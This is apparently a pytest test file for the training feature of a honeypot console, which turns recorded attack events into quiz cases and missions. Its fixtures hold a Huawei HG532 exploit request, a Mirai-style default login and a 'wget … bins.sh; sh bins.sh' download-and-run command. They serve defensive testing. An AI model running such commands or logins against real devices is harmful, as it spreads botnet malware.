import json
import time

import pytest
from test_console_v2 import make_web, rec

from flensburg.console.config import MemoryConfig, PracticeConfig
from flensburg.console.memory import DAY, LongMemory
from flensburg.console.practice import MISSION_BY_ID, Practice, make_questions

T = 1_800_000_000.0


class FakeKev:
    def get(self, cve):
        return {"name": "x"} if cve == "CVE-2017-17215" else None


def practice(tmp_path, **cfg):
    p = Practice(PracticeConfig(**cfg), tmp_path)
    p.open()
    p.kev = FakeKev()
    return p


def exploit_event(ip="192.0.2.1", t=T):
    return {"t": t, "ip": ip, "k": "payload", "dp": 37215, "x": "http POST /ctrlt",
            "ex": ["huawei-hg532"], "tg": ["exploit:huawei-hg532", "activity:dropper"],
            "iv": 3, "why": ["exploit:huawei-hg532", "kev", "dropper"],
            "g": {"cc": "NL", "country": "Netherlands", "asn": 64500, "org": "Example"},
            "d": {"method": "POST", "path": "/ctrlt/DeviceUpgrade_1", "data_b64": "eA=="}}


def test_questions_have_the_consoles_answers():
    qs = {q["id"]: q for q in make_questions(exploit_event(), False, FakeKev(), 1)}
    assert qs["doing"]["answer"] == "Exploiting a known vulnerability"
    assert qs["doing"]["answer"] in qs["doing"]["options"] and len(qs["doing"]["options"]) == 4
    assert qs["exploit"]["answer"] in qs["exploit"]["options"]
    assert qs["kev"]["answer"] == "Yes"
    assert qs["listed"]["answer"] == "No" and qs["seen"]["answer"] == "No"
    assert qs["verdict"]["answer"].startswith("Malicious")
    session = {"t": T, "ip": "192.0.2.2", "k": "session", "d": {"commands": ["sh"]},
               "fm": [["family:mirai", "enable system shell"]], "tg": ["family:mirai"]}
    qs = {q["id"]: q for q in make_questions(session, None, None, 2)}
    assert qs["doing"]["answer"] == "Running commands in a shell"
    assert qs["family"]["answer"] == "Mirai family" and "seen" not in qs and "kev" not in qs


def test_cases_open_answer_and_score(tmp_path):
    p = practice(tmp_path)
    cid = p.observe(exploit_event())
    assert cid is not None
    assert p.observe(exploit_event(t=T + 5)) is None  # one case per source a day
    assert p.observe({**exploit_event("192.0.2.9"), "iv": 2}) is None
    case = p.case(cid)
    assert case["status"] == "open"
    assert "ex" not in case["event"] and "why" not in case["event"]  # evidence only
    assert all("answer" not in q for q in case["questions"])
    truth = {q["id"]: q["answer"] for q in make_questions(exploit_event(), None, FakeKev(),
                                                          cid)}
    answers = dict(truth, listed="Yes")
    solved = p.answer(cid, answers, "back", now=T + 60)
    assert solved["status"] == "solved" and solved["score"] == solved["max"] - 10
    assert any(q["given"] == "Yes" and q["answer"] == "No" for q in solved["questions"])
    with pytest.raises(ValueError):
        p.answer(cid, answers, None)
    s = p.summary(now=T + 60)
    assert s["cases_solved"] == 1 and s["points"] == solved["score"] and s["streak"] == 1
    assert s["recent"][0]["id"] == cid and not s["open"]


def test_cases_per_day_and_skip(tmp_path):
    p = practice(tmp_path, cases_per_day=2)
    ids = [p.observe(exploit_event(f"192.0.2.{i}")) for i in range(4)]
    assert ids[2] is None and ids[3] is None
    assert p.skip(ids[0]) and not p.skip(ids[0])


def test_missions_and_logbook(tmp_path):
    p = practice(tmp_path)
    p.observe(exploit_event(), last_day=None)
    missions = p.missions
    assert len(missions) == 3 and len(set(missions)) == 3
    # Make every mission qualify for one address, then check a right and a wrong answer.
    p.missions = list(MISSION_BY_ID)
    held = {"t": T + 10, "ip": "198.51.100.7", "k": "tarpit_exit", "why": ["held:400"],
            "d": {"duration_s": 400}, "g": {"cc": "BR", "country": "Brazil"}}
    p.observe(held)
    mid = missions[0]
    p.db.execute("INSERT OR IGNORE INTO matches VALUES (?, ?, ?)", (int(T // DAY), mid,
                                                                       "203.0.113.1"))
    assert p.submit_mission(mid, "203.0.113.2", now=T)["ok"] is False
    res = p.submit_mission(mid, "203.0.113.1", now=T)
    assert res["ok"] and res["qualified"] >= 1
    with pytest.raises(KeyError):
        p.submit_mission("nope", "203.0.113.1", now=T)
    assert MISSION_BY_ID["patient"].check(held)
    p.flush(now=T + 20)
    s = p.summary(now=T + 20)
    day = s["logbook"][0]
    assert day["records"] == 2 and day["countries"] == 2
    assert day["best"]["ip"] == "192.0.2.1" and day["tarpit"]["s"] == 400
    kinds = {(n["kind"], n["key"]) for n in day["new"]}
    assert ("country", "NL") in kinds and ("exploit", "exploit:huawei-hg532") in kinds
    assert s["missions_done"] == 1 and s["points"] == 20


def test_first_ever_survives_a_restart(tmp_path):
    p = practice(tmp_path)
    p.observe(exploit_event())
    p.close()
    q = practice(tmp_path)
    q.observe(exploit_event("192.0.2.5", t=T + DAY))
    q.flush(now=T + DAY)
    assert q.summary(now=T + DAY)["logbook"][0]["new"] == []


def test_predictions_settle_from_memory(tmp_path):
    mem = LongMemory(MemoryConfig(), tmp_path)
    p = practice(tmp_path)
    p.memory = mem
    cid = p.observe(exploit_event())
    p.answer(cid, {}, "back", now=T)
    mem.source_history = lambda ip: {"days": [{"day": (int(T // DAY) + 2) * DAY}]}
    p.flush(now=T + 3 * DAY)
    assert p.case(cid)["outcome"] == "back"
    assert p.summary(now=T + 3 * DAY)["predictions"] == {"settled": 1, "right": 1}


def test_hub_opens_cases_and_web_answers(tmp_path):
    p = practice(tmp_path)
    hub, webapp = make_web(tmp_path)
    hub.practice = p
    webapp.practice = p
    r = rec(1, ip="192.0.2.30", port=23, kind="session")
    r["detail"] = {"handler": "shell", "logins": [["root", "xc3511"]], "logged_in": True,
                   "commands": ["enable", "system", "shell", "sh", "/bin/busybox ECCHI",
                                "wget http://203.0.113.9/bins.sh; sh bins.sh"]}
    r["ts"] = time.time()
    hub.publish("vps", r)
    e = json.loads(hub.buffer[-1])
    assert e["iv"] >= 3
    assert p.summary()["open"][0]["ip"] == "192.0.2.30"
